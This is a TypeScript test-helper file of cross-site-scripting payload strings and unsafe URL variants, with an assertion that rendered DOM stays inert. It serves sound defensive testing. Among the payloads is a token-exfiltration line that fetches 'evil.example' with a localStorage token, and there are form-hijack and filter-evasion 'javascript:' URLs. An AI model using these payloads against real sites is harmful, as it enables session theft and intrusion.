// Hostile strings for cross-site-scripting regression tests, and a structural "is this DOM
// inert?" assertion. Every payload, if it were ever parsed as HTML, would set `window.__xss`
// (or call out to a canary host) — so a test can prove both that the text is shown literally
// and that nothing executable was created from it.
//
// jsdom does not run inline handlers for elements built from strings the way a browser does
// (no image loading, no script execution), so the jsdom tests assert STRUCTURE: the payload
// produced no elements and no attributes. Actual non-execution is asserted in a real browser
// by e2e/map-popup-xss.e2e.cjs.
import { expect } from 'vitest';

export const XSS_PAYLOADS: ReadonlyArray<readonly [label: string, payload: string]> = [
  ['script tag', '<script>window.__xss=1</script>'],
  ['img onerror', '<img src=x onerror="window.__xss=1">'],
  ['svg onload', '<svg onload="window.__xss=1"></svg>'],
  ['double-quote attribute breakout', '"><img src=x onerror="window.__xss=1">'],
  ['single-quote attribute breakout', "' onmouseover='window.__xss=1' x='"],
  ['javascript: link', '<a href="javascript:window.__xss=1">Get directions</a>'],
  ['event handler on a harmless-looking tag', '<strong onclick="window.__xss=1">Lovely flat</strong>'],
  ['closing-tag breakout', '</h4></div></strong><script>window.__xss=1</script>'],
  ['iframe srcdoc', '<iframe srcdoc="<script>parent.__xss=1</script>"></iframe>'],
  ['style / css injection', '<style>*{display:none}</style><link rel=stylesheet href=//evil.example/x.css>'],
  ['form hijack', '<form action="https://evil.example/steal"><input name=pin><button>Unlock</button></form>'],
  [
    'token exfiltration',
    `<img src=x onerror="fetch('https://evil.example/?t='+localStorage.getItem('weespas_token'))">`,
  ],
];

/** URL values that must never end up in an `src` / `href` / window.open as-is. */
export const UNSAFE_URLS: readonly string[] = [
  'javascript:window.__xss=1',
  'JaVaScRiPt:window.__xss=1',
  ' javascript:window.__xss=1',
  'java\tscript:window.__xss=1',
  'java\nscript:window.__xss=1',
  '\u0001javascript:window.__xss=1',
  'data:text/html,<script>window.__xss=1</script>',
  'data:image/svg+xml,<svg onload="window.__xss=1"/>',
  'vbscript:msgbox(1)',
  'blob:https://evil.example/1234',
  'file:///etc/passwd',
  '//evil.example/x.png" onerror="window.__xss=1',
  'x" onerror="window.__xss=1',
];

const EXECUTABLE_ELEMENTS =
  'script, iframe, object, embed, svg, math, style, link, meta, base, form, input, textarea, select, a, video, audio, source, template, noscript';
const URL_ATTRIBUTES = ['href', 'src', 'action', 'formaction', 'xlink:href', 'srcset', 'poster', 'data'];

interface InertOptions {
  /** Tag names (lower-case) the surrounding component legitimately renders. */
  allowedTags: readonly string[];
  /** Attribute names the surrounding component legitimately sets. */
  allowedAttributes: readonly string[];
}

/**
 * Assert that `root` contains only the elements/attributes the component itself builds:
 * nothing executable, no event-handler attributes, no non-http(s) URL attributes. If a payload
 * had been parsed as HTML it would add a tag or an attribute and fail one of these.
 */
export function expectInert(root: Element, { allowedTags, allowedAttributes }: InertOptions): void {
  expect(root.querySelectorAll(EXECUTABLE_ELEMENTS).length, 'executable / injected elements').toBe(0);

  const allowedTagSet = new Set(allowedTags);
  const allowedAttrSet = new Set(allowedAttributes);
  for (const el of [root, ...Array.from(root.querySelectorAll('*'))]) {
    const tag = el.tagName.toLowerCase();
    expect(allowedTagSet.has(tag), `unexpected <${tag}> element`).toBe(true);
    for (const attr of Array.from(el.attributes)) {
      const name = attr.name.toLowerCase();
      expect(name.startsWith('on'), `event-handler attribute ${name} on <${tag}>`).toBe(false);
      expect(allowedAttrSet.has(name), `unexpected attribute ${name} on <${tag}>`).toBe(true);
      if (URL_ATTRIBUTES.includes(name)) {
        expect(/^https?:\/\//i.test(attr.value), `non-http(s) URL in ${name}: ${attr.value}`).toBe(true);
      }
    }
  }
  expect((globalThis as { __xss?: unknown }).__xss, 'payload executed').toBeUndefined();
}
